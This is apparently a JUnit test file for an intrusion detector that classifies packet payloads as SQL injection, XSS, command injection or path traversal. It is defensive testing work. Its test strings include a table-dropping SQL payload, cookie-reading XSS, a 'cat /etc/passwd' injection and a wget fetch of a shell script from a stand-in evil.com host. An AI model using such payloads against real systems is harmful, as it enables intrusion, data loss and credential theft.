package com.tsf.dpi.dpiengine.detector;

import com.tsf.dpi.common.enums.ThreatType;
import com.tsf.dpi.dpiengine.model.InspectionPacket;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import static org.assertj.core.api.Assertions.assertThat;

class InjectionDetectorTest {

    private InjectionDetector detector;

    @BeforeEach
    void setUp() { detector = new InjectionDetector(); }

    @ParameterizedTest
    @ValueSource(strings = {
            "SELECT * FROM users WHERE id=1",
            "1 UNION SELECT username,password FROM users",
            "'; DROP TABLE users; --",
            "1' OR '1'='1"
    })
    void detect_returnsSqlInjection_forSqlPayloads(String payload) {
        var packet = packet(payload);
        var result = detector.detect(packet);
        assertThat(result.isThreatDetected()).isTrue();
        assertThat(result.getThreatType()).isEqualTo(ThreatType.SQL_INJECTION);
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "<script>alert('xss')</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(document.cookie)",
            "<iframe src='http://evil.com'>"
    })
    void detect_returnsXss_forXssPayloads(String payload) {
        var result = detector.detect(packet(payload));
        assertThat(result.isThreatDetected()).isTrue();
        assertThat(result.getThreatType()).isEqualTo(ThreatType.XSS);
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "; ls -la",
            "| cat /etc/passwd",
            "&& wget http://evil.com/shell.sh"
    })
    void detect_returnsCommandInjection_forCommandPayloads(String payload) {
        var result = detector.detect(packet(payload));
        assertThat(result.isThreatDetected()).isTrue();
        assertThat(result.getThreatType()).isEqualTo(ThreatType.COMMAND_INJECTION);
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "../../../etc/passwd",
            "..\\..\\windows\\system32",
            "%2e%2e%2fetc%2fpasswd"
    })
    void detect_returnsPathTraversal_forTraversalPayloads(String payload) {
        var result = detector.detect(packet(payload));
        assertThat(result.isThreatDetected()).isTrue();
        assertThat(result.getThreatType()).isEqualTo(ThreatType.PATH_TRAVERSAL);
    }

    @Test
    void detect_returnsClean_forNormalPayload() {
        var result = detector.detect(packet("GET /index.html HTTP/1.1"));
        assertThat(result.isThreatDetected()).isFalse();
    }

    @Test
    void detect_returnsClean_forNullPayload() {
        var packet = InspectionPacket.builder()
                .sourceIp("1.2.3.4").payload(null).build();
        var result = detector.detect(packet);
        assertThat(result.isThreatDetected()).isFalse();
    }

    @Test
    void getPriority_returnsOne() {
        assertThat(detector.getPriority()).isEqualTo(1);
    }

    private InspectionPacket packet(String payload) {
        return InspectionPacket.builder()
                .sourceIp("1.2.3.4")
                .destinationIp("10.0.0.1")
                .protocol("HTTP")
                .payload(payload)
                .build();
    }
}